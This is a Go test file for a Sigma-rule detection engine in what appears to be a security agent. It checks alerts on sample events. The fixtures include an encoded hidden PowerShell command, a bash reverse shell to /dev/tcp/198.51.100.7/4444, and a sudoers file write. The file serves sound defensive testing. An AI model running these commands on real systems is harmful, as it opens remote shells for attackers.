package sigma

import (
	"context"
	"os"
	"path/filepath"
	"testing"
	"time"

	"github.com/octesy/octaguard-agent/internal/engines"
)

func TestBuiltinRulesDetectPowerShellAndReverseShell(t *testing.T) {
	eng := New(Config{Hostname: "WIN-FIN-04"})
	if eng.RuleCount() < 6 {
		t.Fatalf("expected at least 6 built-in rules, got %d", eng.RuleCount())
	}

	psAlerts := eng.EvaluateEvent(LogEvent{
		"category":    "process_creation",
		"image":       `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`,
		"commandLine": "powershell.exe -NoP -W Hidden -enc SQBFAFgA",
		"pid":         4120,
	})
	if len(psAlerts) == 0 {
		t.Fatalf("expected SIGMA-T1059-001 to trigger on encoded PowerShell")
	}
	if psAlerts[0].RuleID != "SIGMA-T1059-001" {
		t.Fatalf("unexpected rule ID: %s", psAlerts[0].RuleID)
	}
	if psAlerts[0].Severity != engines.SeverityCritical {
		t.Fatalf("expected critical severity, got %s", psAlerts[0].Severity)
	}

	benignAlerts := eng.EvaluateEvent(LogEvent{
		"category":    "process_creation",
		"image":       `C:\Windows\System32\notepad.exe`,
		"commandLine": "notepad.exe notes.txt",
		"pid":         1001,
	})
	if len(benignAlerts) != 0 {
		t.Fatalf("expected 0 alerts for benign notepad event, got %d", len(benignAlerts))
	}

	revAlerts := eng.EvaluateEvent(LogEvent{
		"category":    "process_creation",
		"commandLine": "bash -i >& /dev/tcp/198.51.100.7/4444 0>&1",
		"pid":         8812,
	})
	if len(revAlerts) == 0 || revAlerts[0].RuleID != "SIGMA-T1059-004" {
		t.Fatalf("expected SIGMA-T1059-004 reverse shell alert, got %+v", revAlerts)
	}
}

func TestCustomSigmaModifiersAndBooleanLogic(t *testing.T) {
	eng := New(Config{Hostname: "SRV-EDGE-01"})
	_, err := eng.LoadRuleYAML(`
id: SIGMA-CUSTOM-CIDR
title: Admin Tool From Untrusted Subnet
level: high
tags:
  - attack.lateral_movement
  - attack.t1021
detection:
  selection_tool:
    commandLine|all|contains:
      - 'ssh'
      - 'root@'
  filter_corp:
    srcIp|cidr:
      - '10.0.0.0/8'
  condition: selection_tool and not filter_corp
`)
	if err != nil {
		t.Fatalf("failed to load custom rule: %v", err)
	}

	internal := eng.EvaluateEvent(LogEvent{
		"commandLine": "ssh root@10.1.2.3",
		"srcIp":       "10.5.4.2",
	})
	if len(internal) != 0 {
		t.Fatalf("expected internal CIDR filter to suppress alert, got %+v", internal)
	}

	external := eng.EvaluateEvent(LogEvent{
		"commandLine": "ssh root@10.1.2.3",
		"srcIp":       "203.0.113.9",
	})
	found := false
	for _, a := range external {
		if a.RuleID == "SIGMA-CUSTOM-CIDR" {
			found = true
		}
	}
	if !found {
		t.Fatalf("expected SIGMA-CUSTOM-CIDR to fire for external source IP")
	}
}

func TestSigmaEventFeedTailing(t *testing.T) {
	dir := t.TempDir()
	feed := filepath.Join(dir, "events.jsonl")
	if err := os.WriteFile(feed, nil, 0o600); err != nil {
		t.Fatal(err)
	}

	eng := New(Config{
		Hostname:      "LIN-APP-02",
		EventFeedPath: feed,
		PollInterval:  40 * time.Millisecond,
	})

	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()
	got := make(chan engines.Alert, 2)
	go func() {
		_ = eng.Start(ctx, func(a engines.Alert) {
			got <- a
		})
	}()

	time.Sleep(60 * time.Millisecond)
	f, err := os.OpenFile(feed, os.O_APPEND|os.O_WRONLY, 0o600)
	if err != nil {
		t.Fatal(err)
	}
	_, _ = f.WriteString(`{"category":"file_event","path":"/etc/sudoers","user":"www-data"}` + "\n")
	_ = f.Close()

	select {
	case a := <-got:
		if a.RuleID != "SIGMA-T1548-001" {
			t.Fatalf("expected SIGMA-T1548-001, got %s", a.RuleID)
		}
	case <-ctx.Done():
		t.Fatalf("timed out waiting for tailed Sigma alert")
	}
}
